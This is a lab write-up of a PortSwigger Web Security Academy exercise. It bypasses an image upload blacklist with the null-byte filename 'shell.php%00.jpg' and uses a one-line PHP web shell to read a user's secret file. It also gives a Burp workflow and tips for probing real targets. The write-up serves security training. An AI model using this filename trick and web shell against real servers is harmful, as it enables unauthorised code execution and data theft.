## Lab

**PortSwigger Web Security Academy — File Upload**

**Lab:** Web shell upload via obfuscated file extension

**Credentials:**

```text
Username: wiener
Password: peter
```

---

# 1. Objective

The application contains a vulnerable image upload function.

Certain file extensions are blacklisted, but the blacklist can be bypassed using a classic **obfuscation technique**.

The goal is to:

1. Login as `wiener`.
    
2. Upload a PHP web shell.
    
3. Bypass the file-extension restriction.
    
4. Access the uploaded PHP file.
    
5. Use it to read:
    

```text
/home/carlos/secret
```

6. Submit the returned secret to solve the lab.
    

---

# 2. Initial Testing

After logging in with:

```text
wiener:peter
```

I found an avatar/image upload functionality.

I first attempted to upload:

```text
shell.php
```

The application rejected it with:

```text
Sorry, only JPG & PNG files are allowed
```

This indicates that the application performs some form of filename/extension validation.

---

# 3. Identifying the Weakness

The lab description gives an important clue:

```text
Classic obfuscation technique
```

Instead of using a normal `.php` extension, I modified the filename to:

```text
shell.php%00.jpg
```

The `%00` represents a **null byte**.

The purpose is to create a difference between how different parts of the application interpret the filename.

---

# 4. Upload

The modified filename was:

```text
shell.php%00.jpg
```

The application accepted the upload.

Interestingly, the uploaded file was ultimately stored as:

```text
shell.php
```

This is the important behavior.

The validation logic saw something equivalent to:

```text
shell.php.jpg
```

and allowed it because it appeared to have a permitted image extension.

But another part of the application interpreted the null byte as the end of the filename and stored/handled it as:

```text
shell.php
```

---

# 5. Why the Bypass Works

The vulnerability is caused by **inconsistent filename parsing**.

Conceptually:

```text
Attacker Input
     ↓
shell.php%00.jpg
     ↓
Validation
     ↓
Sees .jpg
     ↓
Allowed
     ↓
Storage / filename processing
     ↓
Null byte terminates filename
     ↓
shell.php
```

This creates a **parser differential** between the validation logic and the filesystem/storage layer.

---

# 6. Web Shell

The uploaded PHP file contained a basic web shell:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>
```

This code reads:

```text
/home/carlos/secret
```

and prints its contents into the HTTP response.

---

# 7. Accessing the Uploaded File

After the upload, I accessed the resulting PHP file through its uploaded-file URL.

The application treated the file as:

```text
shell.php
```

instead of:

```text
shell.php.jpg
```

The PHP code was executed by the server.

The response contained:

```text
[CARLOS_SECRET]
```

I copied the returned secret and submitted it using the **Submit solution** button in the lab banner.

The lab was successfully solved.

---

# 8. Complete Attack Chain

```text
Image Upload
     ↓
shell.php
     ↓
Rejected
     ↓
Obfuscate filename
     ↓
shell.php%00.jpg
     ↓
Validation sees .jpg
     ↓
Upload accepted
     ↓
Null byte changes filename interpretation
     ↓
Stored/handled as shell.php
     ↓
PHP execution
     ↓
Read /home/carlos/secret
     ↓
Remote Code Execution
```

---

# 9. Core Vulnerability

The main vulnerability is not simply:

```text
PHP upload
```

The actual weakness is:

```text
Inconsistent parsing of the filename
```

The validation layer and the file handling layer interpret:

```text
shell.php%00.jpg
```

differently.

This allows the attacker to bypass the extension restriction.

---

# 10. Important Concept — Null Byte

The null byte is represented as:

```text
%00
```

Historically, some applications and libraries treated a null byte as a string terminator:

```text
shell.php\0.jpg
```

could effectively become:

```text
shell.php
```

to one component while another component still sees:

```text
shell.php.jpg
```

This difference can result in a security bypass.

Modern frameworks and languages often handle null bytes more safely, so this technique is **context-dependent** and should not be assumed to work everywhere.

---

# 11. What to Look for in Real Targets

When you encounter an upload restriction such as:

```text
Only JPG and PNG files are allowed
```

don't immediately assume the validation is secure.

Investigate how the application handles:

```text
Filename
Extension
URL encoding
Null bytes
Double encoding
Path normalization
Unicode normalization
Case normalization
```

The key question is:

> **Do all components of the application interpret the filename in exactly the same way?**

---

# 12. Burp Workflow

A practical workflow:

```text
Browser
   ↓
Upload normal image
   ↓
Capture request with Burp
   ↓
Send to Repeater
   ↓
Modify filename
   ↓
shell.php%00.jpg
   ↓
Observe response
   ↓
Check resulting filename
   ↓
Request uploaded file
   ↓
Verify execution
```

---

# 13. Important Observation

The most important evidence in this lab was:

```text
Input:
shell.php%00.jpg

Result:
Uploaded as shell.php
```

This proves that different components interpreted the filename differently.

That is the key indicator of the vulnerability.

---

# 14. Lab Classification

```text
Category:
File Upload

Primary Technique:
Obfuscated File Extension

Obfuscation:
Null Byte (%00)

Underlying Weakness:
Inconsistent Filename Parsing

Impact:
Remote Code Execution

Payload:
PHP Web Shell
```

---

# 15. Related Files

This lab belongs primarily to:

```text
File-Upload-Validation-Bypass.md
```

It should also be reviewed alongside:

```text
File-Upload-File-Execution.md
File-Upload-Advanced-Techniques.md
```

because the attack combines:

```text
Extension Validation Bypass
        +
Filename Parsing
        +
PHP Execution
```

---

# 16. Key Takeaways

- A blacklist can be bypassed when filename parsing is inconsistent.
    
- `%00` represents a null-byte encoding.
    
- Validation may see `.jpg` while another component sees `.php`.
    
- Always determine what filename was actually stored.
    
- Upload acceptance alone does not prove RCE.
    
- Always verify whether the uploaded file is actually executed.
    
- The final impact depends on the server's handling of the uploaded file.
    

---

# 17. One-Line Summary

> **A null-byte obfuscation (`%00`) caused the upload validation and file-handling logic to interpret the filename differently, allowing `shell.php%00.jpg` to bypass the image-extension blacklist and be executed as PHP, resulting in Remote Code Execution.**